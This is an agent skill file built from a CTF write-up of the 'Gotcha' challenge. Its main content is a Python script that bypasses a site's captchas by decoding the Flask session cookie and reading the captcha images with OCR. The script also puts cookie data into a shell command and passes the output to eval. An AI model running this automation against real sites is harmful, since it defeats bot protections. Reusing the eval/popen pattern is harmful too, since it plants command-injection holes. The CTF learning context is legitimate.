---
id: challenge-gotcha-b22592
name: Gotcha
description: 89 solves / 50 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: misc
triggers: [gotcha, encoding, grey cat the flag 2023 qualifiers]
tools: [python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-8439d1968648
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Gotcha

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-8439d1968648.json` (`TECH-DB9B68C92015F9A9`)
**Source validation:** `imported`

## When to use

- Gotcha
- encoding
- Grey Cat The Flag 2023 Qualifiers

## Steps

### 1. Find the flag

Home page: In here, we need to solve 100 custom Captcha within 2 minutes. So... We need to automate this... To do so, I'll write a Python script: Note: You'll need to keep the script running. Sometimes it doesn't have enough time to solve 100 captcha. Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
from base64 import b64decode
from PIL import Image
import pytesseract
import io
import os
from time import time
from bs4 import BeautifulSoup

class SolveCaptcha:
    def __init__(self, url):
        self.url = url
        self.requestSession = requests.Session()

    def sendCaptcha(self):
        requestResult = self.requestSession.get(self.url)
        sessionCookie = requestResult.headers['Set-Cookie'].split(';')[0].split('=')[1]
        # Decode the session cookie via `flask-unsign`, as I couldn't find a better way decode that
        # The eval() is to convert JSON data into dictionary data type
        decodedSessionCookie = eval(os.popen(f'/home/siunam/.local/bin/flask-unsign --decode --cookie "{sessionCookie}"').read().strip())
        expiryTime = decodedSessionCookie['expiry']
        remainingTime = expiryTime - time()

        # Using OCR to convert image to text
        # The implementation of OCR is generated from ChatGPT
        captchaImageBytes = b64decode(decodedSessionCookie['img'])
        captchaImage = Image.open(io.BytesIO(captchaImageBytes))
        captchaText = pytesseract.image_to_string(captchaImage).strip().upper()

        data = {'captcha': captchaText}
        requestResult = self.requestSession.post(f'{self.url}/submit', data=data)

        if 'Oh no, you got it wrong' in requestResult.text:
            print(f'[-] Captcha failed: {captchaText}')
            return
        
        if 'Congrats you got it right' in requestResult.text:
            print(f'[+] Score: {decodedSessionCookie["score"]}, ID: {decodedSessionCookie["id"]}, Remaining time: {remainingTime:.2f}s\n')
            if int(decodedSessionCookie["score"]) >= 100:
                soup = BeautifulSoup(requestResult.text, 'html.parser')
                print(soup.text.strip())
                return

if __name__ == '__main__':
    url = 'http://{target_ip}:5003'
    solveCaptcha = SolveCaptcha(url)

    while True:
        solveCaptcha.sendCaptcha()
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Misc/Gotcha)-[2023.05.20|15:25:03(HKT)] └> python3 solve.py [...] [-] Captcha failed: EFWFE [+] Score: 99, ID: 9f1ba4dff5dca800993fe11281d7b64a5848923a8d3ece54e565d581e111ed5c5f4c8a53483cf2b123dc08d7e9409b70f9cc78649c911dd59f4df1e94a8936d8259f8399bc2bc7fa2131710ee6d15dfe9a98862fc13ee78815a2532e9c9db94d5cf619aa456da217cc374e0820051c2a3e29cd3fa943dfd37121ede5c553a5b860e1b50ea7c023d4f1bc5b320bfa7c2e481f5660baca56eef3b633c3d6f1814dee5e85992cf6

## Placeholders to review

`PIL`, `OCR`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
